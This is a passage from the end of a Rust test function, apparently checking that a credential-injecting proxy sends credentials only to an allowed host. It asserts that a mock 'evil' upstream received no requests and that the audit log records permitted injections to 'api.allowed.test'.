    assert_eq!(audit_hits, 0);
    assert_eq!(final_audit.allowed_injections, 2);
    assert_eq!(evil_upstream.hits(), 0);
    assert!(
        final_audit
            .events
            .iter()
            .any(|e| e.action == AuditAction::AllowedCredentialInjected
                && e.host.as_deref() == Some("api.allowed.test")
                && e.status_code == Some(200))
    );
}
